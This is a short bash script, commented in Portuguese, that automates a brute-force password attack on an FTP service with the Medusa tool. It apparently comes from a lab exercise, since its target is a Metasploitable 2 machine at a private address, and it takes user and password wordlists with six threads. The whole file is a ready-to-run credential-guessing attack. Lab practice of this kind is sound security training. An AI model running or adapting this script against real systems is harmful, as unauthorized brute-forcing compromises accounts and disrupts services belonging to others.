#!/bin/bash
# Script de automação do ataque de força bruta contra serviço FTP utilizando Medusa
# Alvo: Metasploitable 2 (192.168.56.101)

ALVO="192.168.56.101"
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/senhas.txt"
THREADS=6

echo "[*] Iniciando ataque de forca bruta em FTP contra $ALVO..."
medusa -h "$ALVO" -U "$USERS" -P "$PASSWORDS" -M ftp -t "$THREADS"
